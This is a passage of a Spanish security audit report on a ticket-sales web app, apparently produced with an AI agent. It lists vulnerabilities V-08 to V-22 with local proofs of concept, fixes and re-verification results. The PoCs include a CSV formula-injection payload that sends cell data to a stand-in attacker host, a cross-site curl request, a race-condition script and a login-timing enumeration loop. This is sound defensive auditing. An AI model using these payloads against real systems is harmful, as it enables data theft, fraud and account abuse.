| **Rama/commit del fix** | `fix/v07-carrera-estado-boleto` @ `a1aeeea` |

---

### V-08 — Carrera en el folio: ventas huérfanas

| Campo | Valor |
|---|---|
| **ID** | V-08 |
| **Severidad** | **Media**. Es fácil que ocurra con dos taquillas registrando a la vez: da un 500 y deja una venta cobrada sin boleto que suma en ingresos; si el admin reintenta, la venta sale duplicada en los reportes. Es un problema de integridad, no de confidencialidad. |
| **Archivo:línea** | `apps/backend/src/application/use-cases/ventas/registrar-venta.use-case.ts:34-43` (Venta y Boleto sin transacción); `apps/backend/src/application/use-cases/boletos/generar-boleto.use-case.ts:45-56` (count y después create); `apps/backend/src/infrastructure/persistence/prisma/repositories/venta.prisma.repository.ts:51-60`; la suma de ingresos está en `dashboard.prisma.repository.ts:44` |
| **Descripción** | El folio es `RV<año>-<conteo de ventas del año>`. Dos ventas simultáneas obtienen el mismo número; la segunda choca con `Boleto.folio @unique`, y su `Venta`, ya insertada, queda sin boleto. |
| **Prueba de concepto LOCAL** | 4 `POST /ventas` concurrentes con `montoTotal: 100`. Resultado: `[[201,"RV2026-011"],[201,"RV2026-010"],[201,"RV2026-013"],[500,"sin boleto"]]`. En la BD queda `Folio PoC 3 | 100.00 | (sin folio)`. |
| **Impacto** | El dashboard y los reportes inflan los ingresos, el comprador se queda sin boleto y el reintento duplica la venta. |
| **Recomendación** | Envolver Venta y Boleto en `prisma.$transaction`. Obtener el folio de una `SEQUENCE` de Postgres o de una tabla contador por año con `UPDATE … RETURNING` atómico. Generar y subir el PDF después del commit, de forma idempotente. |
| **Estado** | Requiere aprobación del diff.<br>• **Esquema:** tabla `FolioContador(anio, ultimo)` con backfill: toma el mayor entre el folio máximo y el conteo de ventas del año, en hora de CDMX.<br>• **Folio:** sale de `INSERT … ON CONFLICT DO UPDATE … RETURNING` dentro de un `$transaction` que crea Venta y Boleto; si choca con un folio emitido por código viejo, resincroniza.<br>• **PDF:** se genera después del commit.<br>• **Probado en Postgres efímero:** backfill `2024=1, 2025=4, 2026=5`; el siguiente folio es RV2026-006; 20 ventas concurrentes dan 20 folios distintos y 0 huérfanas; un fallo deshace venta y contador; convive con el código viejo (027 viejo → 028 nuevo).<br>• **Verificación:** backend con 17 suites y 106 tests. |
| **Rama/commit del fix** | `fix/v08-folio-atomico` @ `48ed4be` |

```bash
EVB=<id de un evento activo>
node -e "Promise.all([0,1,2,3].map(i=>fetch('$B/ventas',{method:'POST',headers:{Authorization:'Bearer $A','Content-Type':'application/json'},
 body:JSON.stringify({eventoId:'$EVB',nombreComprador:'Folio PoC '+i,cantidadPersonas:1,montoTotal:100})}).then(async r=>[r.status,(await r.json()).boleto?.folio]))).then(x=>console.log(JSON.stringify(x)))"
docker compose -f infra/docker-compose.yml exec -T db psql -U rave -d ravedb -c \
 "select v.\"nombreComprador\", v.\"montoTotal\", b.folio from \"Venta\" v left join \"Boleto\" b on b.\"ventaId\"=v.id where v.\"nombreComprador\" like 'Folio PoC%'"
```

---

### V-09 — El clonado PRO→PRE expone tokens válidos de PRO y datos personales

| Campo | Valor |
|---|---|
| **ID** | V-09 |
| **Severidad** | **Media**. Quien tenga acceso a PRE (todas sus cuentas comparten una sola contraseña) obtiene boletos válidos de producción y los nombres reales de los compradores (impacto alto). Depende de acceder a PRE, que está detrás de Cloudflare Access (facilidad baja). |
| **Archivo:línea** | `infra/clonar-pro-a-pre.sh:126` (`mc mirror` del bucket completo, incluidos `boletos/*.pdf`); `infra/anonimizar.sql:46-48` (conserva `tokenValidacionHash` y afirma que eso "no agrega exposición"); `infra/anonimizar.sql:40-42` (misma contraseña para todas las cuentas) |
| **Descripción** | El anonimizado conserva el hash del token, y el clonado además copia los **PDF**, que llevan el token **en claro** dentro del QR y el **nombre real** del comprador (el anonimizado solo toca la tabla `Venta`). Por eso, en PRE, `GET /boletos/:id/pdf` entrega un QR válido en PRO. La premisa del comentario en `anonimizar.sql:46-48` es falsa: el secreto viaja en los PDF. |
| **Prueba de concepto LOCAL** | **Solo estático**: reproducirlo exigiría tocar PRE o PRO, y eso está prohibido. En local se confirmó la premisa: el PDF guardado en MinIO contiene el token en claro y su `sha256` coincide con el hash de la BD (Apéndice A). |
| **Impacto** | Fraude de acceso en eventos reales de PRO con boletos aún no usados (el comprador legítimo recibe "YaUtilizado"), y fuga de datos personales que el anonimizado da por eliminados. |
| **Recomendación** | No copiar `boletos/` en el mirror. En PRE, rotar los tokens (`UPDATE "Boleto" SET "tokenValidacionHash" = encode(sha256(gen_random_bytes(32)),'hex'), "pdfUrl" = NULL`) o regenerar los PDF con datos anonimizados. Corregir el comentario. |
| **Estado** | Corregido (pendiente re-verificación).<br>• **Mirror:** `clonar-pro-a-pre.sh` excluye `boletos/` y borra los PDF que hayan quedado en PRE.<br>• **Tokens:** el nuevo `infra/invalidar-boletos.sql` rota los hashes de los tokens y pone `pdfUrl` en NULL **siempre**, también con `--con-datos-reales`.<br>• **Probado** con Postgres y MinIO efímeros.<br>• **Pendiente operativo:** limpiar el PRE actual con los comandos manuales que se entregaron al usuario. |
| **Rama/commit del fix** | `fix/v09-pre-sin-boletos-pro` @ `6a06595` |

---

### V-10 — Precio y cantidad controlados por el cliente

| Campo | Valor |
|---|---|
| **ID** | V-10 |
| **Severidad** | **Media**. Hoy solo afecta a un admin de confianza: es fraude interno (emitir un boleto de N personas declarando un importe ínfimo) y el sistema no lo detecta, porque el dashboard y los reportes, que son el control contable, dan la cifra por buena. Si se abre la venta en línea, pasa a **Crítica**. |
| **Archivo:línea** | `apps/backend/src/application/dtos/ventas.dto.ts:15-22` (`cantidadPersonas` sin `@Max`; `montoTotal` opcional y libre); `apps/backend/src/application/use-cases/ventas/registrar-venta.use-case.ts:38-39`; `apps/backend/prisma/schema.prisma:73` (`precioBase` sin uso en cálculos); `dashboard.prisma.repository.ts:44` |
| **Descripción** | El servidor no calcula el importe: guarda el `montoTotal` que manda el cliente, aunque el evento tenga `precioBase`. |
| **Prueba de concepto LOCAL** | En un evento con `precioBase: 500`, `POST /ventas` con `{"cantidadPersonas":5,"montoTotal":0.01}` → **201**: boleto válido para 5 personas con un ingreso registrado de $0.01. |
| **Impacto** | Desvío de efectivo que el sistema no detecta, reportes financieros poco fiables y riesgo crítico si este flujo se reutiliza para la venta en línea. |
| **Recomendación** | Calcular en el servidor `montoTotal = precioBase × cantidadPersonas`. Si hacen falta descuentos, que sean un campo explícito, acotado y auditado (motivo y usuario). Añadir `@Max` a `cantidadPersonas`. |
| **Estado** | Requiere aprobación del diff. Implementado según la decisión del usuario:<br>• **Cálculo:** solo en el servidor, en centavos enteros. El cliente ya no manda monto (si lo manda, 400).<br>• **Evento sin precio:** 409, salvo cortesía.<br>• **Cortesía:** `esCortesia` + `motivoCortesia` obligatorio, solo para admin. Queda en la bitácora como `VENTA_CORTESIA`, y las ventas con precio 0 como `VENTA_MONTO_CERO`.<br>• **Snapshot:** `precioUnitarioAplicado`, `descuentoAplicado` y `montoTotal` en la misma transacción que el folio.<br>• **`precioBase`:** `@Max(99999999.99)` con 2 decimales.<br>• **Pendiente para la Fase 3:** los cupones. |
| **Rama/commit del fix** | `fix/v10-precio-servidor` @ `10b1f73` |

---

### V-11 — Enumeración de usuarios por tiempo de respuesta

| Campo | Valor |
|---|---|
| **ID** | V-11 |
| **Severidad** | **Baja**. Solo revela qué correos son cuentas activas (impacto bajo), y detrás del BFF el throttling global (V-03) limita la velocidad. |
| **Archivo:línea** | `apps/backend/src/application/use-cases/auth/login.use-case.ts:26-34` |
| **Descripción** | Si el usuario no existe o está inactivo, la respuesta sale antes de bcrypt (costo 12); si existe, se ejecuta la comparación. El mensaje es el mismo, pero el tiempo no. |
| **Prueba de concepto LOCAL** | 3 intentos de cada tipo: correo inexistente ≈ **6-8 ms**; correo existente con contraseña errónea ≈ **218-233 ms**. |
| **Impacto** | Lista de correos del staff para phishing o credential stuffing. |
| **Recomendación** | Cuando no hay usuario o está inactivo, comparar igualmente contra un hash bcrypt fijo antes de responder 401. |
| **Estado** | Requiere aprobación del diff. Cuando el usuario no existe o está inactivo, se compara contra un hash bcrypt fijo de costo 12 antes de responder 401. |
| **Rama/commit del fix** | `fix/v11-login-tiempo-constante` @ `aad6df4` |

```bash
for i in 1 2 3; do
 curl -s -o /dev/null -w "inexistente %{time_total}s\n" -X POST $B/auth/login -H 'Content-Type: application/json' -H "X-Forwarded-For: 192.0.2.$i" -d '{"email":"nadie@rave.local","password":"x"}'
 curl -s -o /dev/null -w "existente   %{time_total}s\n" -X POST $B/auth/login -H 'Content-Type: application/json' -H "X-Forwarded-For: 192.0.2.1$i" -d '{"email":"superadmin@rave.local","password":"x"}'
done
```

---

### V-12 — `logoUrl` / `imagenFondoUrl` como claves libres del bucket

| Campo | Valor |
|---|---|
| **ID** | V-12 |
| **Severidad** | **Baja**. Fijar la clave requiere un admin, y un admin ya puede descargar cualquier PDF. Lo que sí abre es un canal para que un **escaneador** reciba boletos ajenos con su token, y una forma de romper la generación de PDF de un evento. |
| **Archivo:línea** | `apps/backend/src/application/dtos/eventos.dto.ts:21-27,54-60` (`@IsString` sin restricción); `apps/backend/src/application/use-cases/eventos/obtener-logo-evento.use-case.ts:31-33` y `obtener-fondo-evento.use-case.ts:31-33`; `apps/backend/src/presentation/controllers/eventos.controller.ts:71-81` (GET logo y fondo sin `@Roles`, abiertos al escaneador); `generar-boleto.use-case.ts:61-66` |
| **Descripción** | El cliente puede guardar cualquier clave del bucket como logo, y `GET /eventos/:id/logo` la sirve tal cual. |
| **Prueba de concepto LOCAL** | Como admin, `PATCH /eventos/<A>` con `{"logoUrl":"boletos/RV2026-003.pdf"}` → 200. Como **escaneador**, `GET /eventos/<A>/logo` → `200 application/octet-stream 11554B`: es el PDF del boleto, y el QR decodificado coincide con el token real (se restauró después). Con `logoUrl: "../x/y.png"` → 500. |
| **Impacto** | Exposición de boletos con token a roles que no deberían verlos, y PDF de venta rotos si la clave apunta a algo que no es una imagen. |
| **Recomendación** | Aceptar solo claves devueltas por la subida: `@Matches(/^eventos-logos\/[0-9a-f-]{36}\.(jpg|png)$/)` y `@Matches(/^eventos-fondos\/[0-9a-f-]{36}\.(jpg|png)$/)`, o guardar un ID de recurso en vez de la ruta. |
| **Estado** | Corregido (pendiente re-verificación). `@Matches(^eventos-(logos\|fondos)/<uuid>\.(jpg\|png)$)`; `null` se sigue aceptando. 34 casos de class-validator. |
| **Rama/commit del fix** | `fix/v12-claves-imagen-evento` @ `ea03797` |

---

### V-13 — El proxy BFF no valida el Origin (CSRF desde el mismo sitio)

| Campo | Valor |
|---|---|
| **ID** | V-13 |
| **Severidad** | **Baja**. Las cookies `SameSite=Lax` impiden el CSRF desde otro sitio. Solo queda expuesto a orígenes del **mismo sitio** (subdominios del mismo dominio registrable, como el de PRE) o a ataques combinados con otra XSS. |
| **Archivo:línea** | `apps/frontend/src/app/api/proxy/[...path]/route.ts:9-27` (no comprueba `Origin` ni `Sec-Fetch-Site` y reenvía cualquier `Content-Type`); `apps/frontend/src/lib/auth-cookies.ts:21-28` (`sameSite: 'lax'`) |
| **Descripción** | El proxy reenvía cualquier POST o PATCH que lleve la cookie de sesión. Nest acepta `application/x-www-form-urlencoded`, así que basta un `<form>` HTML sin JS. |
| **Prueba de concepto LOCAL** | `curl -X POST localhost:3000/api/proxy/usuarios/escaneadores -H "Origin: https://atacante.example" -H "Sec-Fetch-Site: cross-site" -H "Cookie: rave_at=$A" -H 'Content-Type: application/x-www-form-urlencoded' --data 'nombre=CSRF+PoC&email=csrf-poc%40rave.local&password=CsrfPoc123'` → **201** (usuario creado). Un navegador real no adjuntaría la cookie Lax desde otro sitio, pero sí desde un subdominio hermano. |
| **Impacto** | Acciones de admin forzadas desde cualquier subdominio comprometido del mismo dominio. |
| **Recomendación** | En el proxy, rechazar los métodos no seguros si `Origin` no coincide con el host o si `Sec-Fetch-Site` no es `same-origin`. Reenviar solo `application/json` y `multipart/form-data`. Valorar `SameSite=Strict` para `rave_rt`. |
| **Estado** | Corregido (pendiente re-verificación). Las peticiones mutantes con `Sec-Fetch-Site` distinto de `same-origin`, o con un `Origin` cuyo host no coincide con `x-forwarded-host ?? host`, reciben 403. Los `Content-Type` que no son JSON ni multipart reciben 415. Aplica al proxy, al login y al logout. El PoC original da 403. |
| **Rama/commit del fix** | `fix/v13-proxy-origin` @ `8ac8f2b` |

---

### V-14 — El frontend no envía cabeceras de seguridad

| Campo | Valor |
|---|---|
| **ID** | V-14 |
| **Severidad** | **Baja**. No es explotable por sí sola, pero sin CSP la V-01 se ejecuta sin trabas y el panel se puede enmarcar (clickjacking). |
| **Archivo:línea** | `apps/frontend/next.config.mjs:1-6` (sin `headers()`); `infra/caddy/Caddyfile` (no añade cabeceras) |
| **Descripción** | El helmet del backend no sirve aquí: el navegador solo habla con Next. |
| **Prueba de concepto LOCAL** | `curl -sI localhost:3000/login` devuelve solo `Vary`, `X-Powered-By: Next.js`, `Cache-Control` y `Content-Type`. Faltan CSP, X-Frame-Options/frame-ancestors, X-Content-Type-Options, Referrer-Policy y HSTS. |
| **Impacto** | Agrava V-01, permite clickjacking sobre acciones del admin y revela la tecnología del servidor. |
| **Recomendación** | `headers()` en `next.config.mjs` con una CSP restrictiva (`script-src 'self'` con nonce, `frame-ancestors 'none'`), `X-Content-Type-Options: nosniff`, `Referrer-Policy: same-origin` y HSTS. Añadir `poweredByHeader: false`. |
| **Estado** | Corregido (pendiente re-verificación).<br>• **CSP con nonce:** se genera en `middleware.ts`, con `frame-ancestors 'none'`, nosniff, Referrer-Policy y HSTS, y sin `X-Powered-By`.<br>• **Probado en Edge headless:** login, dashboard y escáner (con cámara falsa) funcionan sin violaciones de CSP, y la XSS inyectada queda bloqueada.<br>• **Alcance:** las rutas `/api/*` quedan fuera del matcher. |
| **Rama/commit del fix** | `fix/v14-cabeceras-frontend` @ `6be0697` |

---

### V-15 — Inyección de fórmulas en CSV/Excel

| Campo | Valor |
|---|---|
| **ID** | V-15 |
| **Severidad** | **Baja**. El valor lo captura un admin (por ejemplo, el nombre que dicta el comprador). Afecta a quien abre el reporte en Excel o Sheets, que suelen avisar antes de ejecutar enlaces. |
| **Archivo:línea** | `apps/backend/src/infrastructure/reports/report-formatter.service.ts:29` (`addRows`) y `:39` (`json2csv` sin escapar fórmulas); `apps/backend/src/application/use-cases/reportes/exportar-reporte.use-case.ts:52-59` |
| **Descripción** | `nombreComprador` y `email` se exportan sin neutralizar los prefijos `= + - @`. |
| **Prueba de concepto LOCAL** | Se registró una venta con `nombreComprador = =HYPERLINK("http://atacante.invalid/?x="&A2,"Ver")`. Después, `GET /reportes/exportar?tipo=ventas&formato=csv` contiene la celda `"=HYPERLINK(""http://atacante.invalid/?x=""&A2,""Ver"")"` intacta. |
| **Impacto** | Exfiltración de celdas del reporte o phishing al abrirlo en una hoja de cálculo. |
| **Recomendación** | Anteponer `'` a los valores de texto que empiecen por `=`, `+`, `-`, `@`, tabulador o retorno de carro, tanto en CSV como en Excel. |
| **Estado** | Corregido (pendiente re-verificación). En CSV y Excel, los textos que empiezan por `= + - @ 	 
` salen con `'` delante; los números no cambian. |
| **Rama/commit del fix** | `fix/v15-formulas-reportes` @ `64e3a82` |

---

### V-16 — Pass-back mediante la salida

| Campo | Valor |
|---|---|
| **ID** | V-16 |
| **Severidad** | **Baja**. La salida con reingreso es una función intencional, pero no tiene ningún control: alguien que ya está dentro marca su salida y le pasa el QR a otra persona por encima de la valla. |
| **Archivo:línea** | `apps/backend/src/application/use-cases/escaneos/validar-salida.use-case.ts:44-97`; `apps/backend/src/domain/entities/boleto.entity.ts:48-61` |
| **Descripción** | La salida devuelve el cupo a `Pendiente` o `ParcialmenteUtilizado` sin tiempo mínimo, sin límite de reingresos, sin alertas y sin opción de desactivarla por evento. |
| **Prueba de concepto LOCAL** | Solo estático: el flujo está documentado como intencional (`00-estado-actual.md` §4) y la lógica es directa. |
| **Impacto** | Varias personas entran con un mismo QR en eventos donde no debería haber reingreso. |
| **Recomendación** | Configuración por evento (`permiteReingreso`), límite de reingresos por boleto, tiempo mínimo entre la salida y la nueva entrada, y una alerta en el panel cuando un boleto acumula salidas. |
| **Estado** | Requiere aprobación del diff.<br>• **Columnas nuevas:** `Evento.permiteReingreso` (por defecto true), `Evento.maxReingresos` (null = sin límite) y `Boleto.salidasRegistradas`.<br>• **Contador:** sube dentro del mismo CAS de la salida.<br>• **Resultados nuevos:** `ReingresoNoPermitido` y `LimiteReingresos`.<br>• **Probado en Postgres efímero:** con 20, 50 y 100 salidas simultáneas y límite 1, solo pasa una.<br>• **Observación:** con la conversión implícita, `"false"` como texto se toma como true (el frontend manda booleanos). |
| **Rama/commit del fix** | `fix/v16-control-reingreso` @ `2dc59f0` |

---

### V-17 — Bitácora incompleta

| Campo | Valor |
|---|---|
| **ID** | V-17 |
| **Severidad** | **Baja**. Dificulta la detección y la investigación forense, sin impacto directo. |
| **Archivo:línea** | `apps/backend/src/application/use-cases/auth/login.use-case.ts:27-33` (los fallos se lanzan antes de registrar); `apps/backend/src/application/use-cases/boletos/cancelar-boleto.use-case.ts:31` y `reembolsar-boleto.use-case.ts:31` (`ipAddress: null`); el resto de acciones registra la IP del BFF (V-03) |
| **Descripción** | No se registran los intentos de login fallidos. Las acciones más sensibles sobre boletos quedan sin IP, y las demás con la IP del contenedor del frontend. |
| **Prueba de concepto LOCAL** | `select accion,"ipAddress",count(*) from "BitacoraAuditoria" group by 1,2` muestra `BOLETO_CANCELADO | (null) | 5`, y los logins vía frontend tienen `::ffff:172.18.0.5`. Tras 10 logins fallidos no aparece ninguna fila nueva. |
| **Impacto** | No se puede detectar la fuerza bruta ni el uso indebido, ni atribuir las acciones a nadie. |
| **Recomendación** | Registrar `LOGIN_FALLIDO` con el email intentado (truncado) y la IP. Pasar el `req.ip` real (ya corregido según V-03) a cancelar, reembolsar y bloquear. |
| **Estado** | Corregido (pendiente re-verificación). `LOGIN_FALLIDO` se registra con el email truncado y la IP real, sin la contraseña y después de bcrypt, así que el tiempo sigue siendo constante. Cancelar, reembolsar y bloquear guardan la IP real. |
| **Rama/commit del fix** | `fix/v17-bitacora-completa` @ `59b1a0a` |

---

### V-18 — Errores de dominio y entradas fuera de rango devuelven 500

| Campo | Valor |
|---|---|
| **ID** | V-18 |
| **Severidad** | **Baja**. No filtra información (el filtro responde con un mensaje genérico) y requiere rol de admin. Ensucia los logs con stack traces y confunde al cliente. |
| **Archivo:línea** | `apps/backend/src/domain/entities/boleto.entity.ts:86-89` y `apps/backend/src/domain/entities/evento.entity.ts:30-33` (lanzan `Error` plano); `apps/backend/src/application/dtos/ventas.dto.ts:15-17` (sin `@Max`; la columna es `Int`); `apps/backend/src/application/dtos/eventos.dto.ts:9-11` (sin `@MaxLength`; `VarChar(1000)` en `schema.prisma:67`); `nombreComprador` sin `@MaxLength` (`VarChar(150)` en `schema.prisma:91`) |
| **Descripción** | Las violaciones de reglas de negocio y los desbordamientos de columna llegan al cliente como 500. |
| **Prueba de concepto LOCAL** | Todas devuelven **500**:<br>• Cancelar un boleto ya cancelado.<br>• Vender en un evento cerrado con un body válido (la venta no se crea).<br>• `cantidadPersonas: 2147483648`.<br>• Una `descripcion` de 1200 caracteres. |
| **Impacto** | Mala experiencia y ruido en la monitorización. Un 500 en un flujo crítico invita a reintentar, y el reintento puede duplicar la operación (V-08). |
| **Recomendación** | Usar excepciones de dominio que se traduzcan a 409 o 400. Poner `@Max` y `@MaxLength` acordes con el esquema. |
| **Estado** | Corregido (pendiente re-verificación).<br>• **Errores de dominio:** `ReglaDeNegocioError` se traduce a 409.<br>• **Ids:** `ParseUUIDPipe` en los 23 `@Param('id')`.<br>• **Validación:** `@MaxLength` acordes al esquema y `@Max(1000)` en `cantidadPersonas`.<br>• **Pendiente:** `precioBase` y `montoTotal` siguen sin `@Max` (son campos de dinero y se verán con V-10). |
| **Rama/commit del fix** | `fix/v18-errores-4xx` @ `5119df3` |

---

## 3.1 Re-verificación del lote 1 (2026-12-09)

Hecha por `security-auditor` con pruebas dinámicas contra los backends y frontends de cada rama, usando Postgres y MinIO efímeros en 127.0.0.1:55440-55441 y Edge headless. Los 7 PoC originales dejaron de funcionar y no se encontraron formas de saltarse los fixes. Con las 7 ramas fusionadas en un árbol temporal pasan el backend (`tsc` y Jest: 16 suites, 99 tests) y el build del frontend con Next 15.

| ID | Veredicto | Observaciones |
|---|---|---|
| V-01 | Cerrado | Se probaron 15 variantes en el navegador (`javascript:`, `//`, `/\`, `%2F%2F`, `%5C`, barra de ancho completo, `/.//`, `/..//`) y todas terminan en el mismo origen. Conviene, como defensa en profundidad, rechazar los segmentos `.`/`..` o comparar `new URL(r, location.origin).origin`. La CSP sigue pendiente (V-14). |
| V-02 | Cerrado | Sin `eventoId` → 400. Escaneador no asignado → 403, tanto en entrada como en salida. Boleto de otro evento → `OtroEvento`. El PoC original (evento cerrado) → `EventoCerrado`. Ver V-20. |
| V-03 | Cerrado con observaciones | El PoC da 200, cuando antes daba 429, y el límite por IP sigue vigente. Fuera de Cloudflare el cliente elige su IP (`apps/frontend/src/lib/ip-cliente.ts:14-19`). En PRE/PRO no es explotable porque Cloudflare pisa `CF-Connecting-IP` y ningún servicio publica puertos. Recomendación: confiar en esa cabecera solo si lo indica una variable de entorno explícita. |
| V-04 | Cerrado | `npm audit --omit=dev --audit-level=high` → 0 vulnerabilidades. Quedan instalados next 15.5.29, React 19.3.1 y postcss 8.5.34. |
| V-05 | Cerrado | Un admin recibe 403 en todas las rutas de `/usuarios/administradores`. Por la vía alternativa `/usuarios/escaneadores/:idSuper` recibe 404. |
| V-06 | Cerrado | Después de cambiar la contraseña o de hacer `POST /auth/logout`, los access y refresh anteriores dan 401. El logout es **global**: cierra la sesión en todos los dispositivos del usuario. `CerrarSesionUseCase` incrementa `tokenVersion` leyendo y luego escribiendo, no con `increment`; el riesgo es bajo. |
| V-07 | Cerrado con observaciones | En 24 carreras en paralelo no hubo ninguna inconsistencia. Ver V-19. |

**Integración (2026-12-09):** los fixes V-01 a V-07 y V-21 entraron en `develop` con cherry-pick, manteniendo el historial lineal, y se hizo push en `6eb59c4` (el CI despliega en PRE). Las verificaciones del `CLAUDE.md` pasaron en el árbol integrado:
- Backend: lint, tsc, Jest con 16 suites y 99 tests, y build.
- Frontend: tsc, lint, 22 tests de vitest, `npm audit --omit=dev` en 0 y build con Next 15.

### V-19 — Mensaje equivocado cuando un escaneo pierde la carrera contra una cancelación

| Campo | Valor |
|---|---|
| **ID** | V-19 |
| **Severidad** | **Baja**. El ingreso se rechaza bien, pero el personal de la puerta y la bitácora reciben una clasificación incorrecta. |
| **Archivo:línea** | `apps/backend/src/application/use-cases/escaneos/validar-entrada.use-case.ts:80,106` (rama `fix/v07-carrera-estado-boleto`); `validar-salida.use-case.ts:76-79,112` |
| **Descripción** | Cuando el CAS falla porque el boleto acaba de pasar a un estado terminal, el reintento devuelve `null` y la respuesta es `YaUtilizado` (o `SinIngresos` en la salida) en vez de `Fraude` con el estado real. |
| **Prueba de concepto LOCAL** | Ocurrió en 14 de las 24 carreras de la re-verificación de V-07. |
| **Impacto** | Mensaje equivocado en la puerta y rastro de auditoría mal clasificado. |
| **Recomendación** | En el reintento, si el boleto releído está en un estado terminal, responder `Fraude` (o `SinIngresos` en la salida) con su estado. |
| **Estado** | Corregido (pendiente re-verificación). Si el CAS falla y el boleto releído está en un estado terminal, la respuesta es `Fraude` con el estado real, tanto en la entrada como en la salida. |
| **Rama/commit del fix** | `fix/v19-mensaje-escaneo-terminal` @ `727fb3c` |

### V-20 — 500 en las rutas nuevas de asignación con un id que no es UUID

| Campo | Valor |
|---|---|
| **ID** | V-20 |
| **Severidad** | **Baja**. Requiere ser admin y no filtra información. |
| **Archivo:línea** | `apps/backend/src/presentation/controllers/eventos.controller.ts:92,99` (rama `fix/v02-escaneo-por-evento`) |
| **Descripción** | `@Param('id')` no usa `ParseUUIDPipe`. Es el mismo patrón que V-18. |
| **Prueba de concepto LOCAL** | `GET /eventos/no-uuid/escaneadores` con sesión de admin → 500. |
| **Impacto** | Ruido en los logs y errores confusos. |
| **Recomendación** | Usar `@Param('id', ParseUUIDPipe)`. Conviene aplicarlo de una vez a todos los `:id` junto con V-18. |
| **Estado** | Corregido en la misma rama que V-18: `GET` y `PUT /eventos/no-uuid/escaneadores` responden 400. |
| **Rama/commit del fix** | `fix/v18-errores-4xx` @ `5119df3` |

### V-21 — El logout del BFF no reenvía la IP del cliente

| Campo | Valor |
|---|---|
| **ID** | V-21 |
| **Severidad** | **Baja**. Es un problema de integración entre V-03 y V-06. |
| **Archivo:línea** | `apps/frontend/src/lib/backend-auth.ts:53-69` (rama `fix/v06-revocar-sesiones`) |
| **Descripción** | `cerrarSesionEnBackend` no pasa `ipCliente(...)` ni al `fetch` de `/auth/logout` ni al `refrescarAccessToken` interno. Se integra sin conflicto porque el parámetro `ip` es opcional. |
| **Prueba de concepto LOCAL** | Estático: se ve al fusionar las ramas. |
| **Impacto** | Los logouts cuentan en el bucket de throttling de la IP del contenedor del frontend. |
| **Recomendación** | Al integrar, pasar `ipCliente(request.headers)` desde la ruta de logout. |
| **Estado** | **Cerrado**. `cerrarSesionEnBackend` recibe la IP y la manda en el logout y en el refresh de reintento. Test `backend-auth.test.ts`, que falla sin el fix. |
| **Rama/commit del fix** | `fix/v21-logout-ip` @ `6eb59c4` |



## 3.2 Re-verificación del lote 2 (2026-12-14)

La hizo `security-auditor` contra backends y frontends propios de cada rama, con Postgres y MinIO efímeros. Ningún PoC original sigue funcionando y no se encontró forma de saltarse los fixes. Al fusionar las 8 ramas sobre `develop` solo hay un conflicto, trivial, en `eventos.dto.ts` (V-12 + V-18). Se resuelve combinando los dos lados: `@Matches` + `@MaxLength(500)`. Con las ramas fusionadas pasan el backend (lint, tsc, Jest con 22 suites y 166 tests, y build) y el frontend (tsc, 27 tests de vitest, lint y build).

| ID | Veredicto | Observaciones |
|---|---|---|
| V-08 | Cerrado con observaciones | **Concurrencia:** 4 y 20 ventas simultáneas → todas 201, con folios distintos y ninguna huérfana. El código viejo, con el mismo PoC, dejaba 17 huérfanas de 20.<br>**Contador desfasado:** se recupera.<br>**Backfill:** correcto.<br>**SQL crudo:** solo usa parámetros enlazados.<br>Ver V-22. |
| V-09 | Cerrado | Los 31 hashes de una copia cambiaron y son únicos, y `pdfUrl` queda en NULL. El `mc mirror --exclude` y el `mc rm` funcionan, también sobre un prefijo vacío. |
| V-11 | Cerrado | Correo inexistente, contraseña errónea y usuario inactivo tardan todos unos 0.24 s (antes, 3-8 ms frente a 240 ms). |
| V-12 | Cerrado | El PoC y 15 variantes de bypass dan 400; la subida legítima sigue funcionando. Los valores que ya están en la BD no se revalidan (con el reinicio de PRE y PRO desaparecen). |
| V-14 | Cerrado con observaciones | CSP con nonce distinto en cada respuesta, sin `unsafe-inline` y sin que el nonce quede en cachés. Ninguna pantalla genera violaciones, y la XSS inyectada queda bloqueada. Ver V-25. Antes de usar `includeSubDomains` en HSTS hay que confirmar que todos los subdominios sirven HTTPS. |
| V-15 | Cerrado | En el `.xlsx` el apóstrofo se ve en la celda; es solo cosmético. |
| V-18 / V-20 | Cerrado con observaciones | Los errores de dominio dan 409, y las longitudes y los ids no UUID dan 400. Siguen dando 500 `montoTotal`/`precioBase` enormes (se verá con V-10) y el email duplicado (V-23). |
| V-19 | Cerrado | 20 de 20 carreras en la entrada y 15 de 15 en la salida responden `Fraude`. |

**Integración del lote 2 (2026-12-14):** las 8 ramas entraron en `develop` con cherry-pick y quedaron en `e167030`. El único conflicto, en `eventos.dto.ts`, se resolvió conservando los dos lados. Pasan el backend (22 suites y 166 tests) y el frontend (27 tests, `npm audit` en 0 y build). Se desplegó en PRE, donde quedan aplicadas las migraciones `evento_escaneador` y `folio_contador`, y `main` avanzó con fast-forward a `e167030`.

**Reinicio de datos (2026-12-14), a petición del usuario:**
- **Respaldo previo:** completo y solo de usuarios, en `/var/backups/rave/{pro,pre}/pre-reinicio-20261214/` y con copia local fuera del repo.
- **PRE:** se vació con `TRUNCATE` de eventos, ventas, boletos, escaneos, asignaciones, configuración, bitácora y contador, y se borró todo el bucket. Los usuarios se conservan. Con esto también queda hecha la limpieza operativa de V-09.
- **PRO:** desplegado en `e167030` con aprobación manual, con el respaldo automático previo `postgres-20261215-061259.dump`. Se vació igual: quedan 5 usuarios y 3 roles, todo lo demás en 0 y el bucket vacío. El health check responde `{"ok":true,"env":"pro","version":"e167030…"}` y las cabeceras de V-14 ya están presentes en producción.

### V-22 — PDF irrecuperable si falla su generación o su subida

| Campo | Valor |
|---|---|
| **ID** | V-22 |
| **Severidad** | **Media**. Queda un boleto válido que nadie puede imprimir ni reenviar, y el 500 empuja al admin a reintentar, lo que duplica la venta. |
| **Archivo:línea** | `apps/backend/src/application/use-cases/ventas/registrar-venta.use-case.ts:39-51`, `generar-boleto.use-case.ts:61-66` y `obtener-pdf-boleto.use-case.ts:15-17` (rama `fix/v08-folio-atomico`) |
| **Descripción** | El PDF se genera después del commit. Si la subida falla, `POST /ventas` responde 500, pero la venta y el boleto ya están guardados con `pdfUrl=null`, y el token en claro se pierde (solo se guarda su hash). Pasaba igual antes de V-08. |
| **Prueba de concepto LOCAL** | Con el bucket de MinIO borrado, `POST /ventas` → 500 y la venta queda guardada; después, `GET /boletos/:id/pdf` → 404. |
| **Impacto** | Boletos cobrados que no se pueden entregar, y ventas duplicadas. |
| **Recomendación** | Un endpoint de admin "regenerar PDF" que rote el token y vuelva a generar el PDF. Que `POST /ventas` no responda 500 cuando la venta sí quedó registrada. |
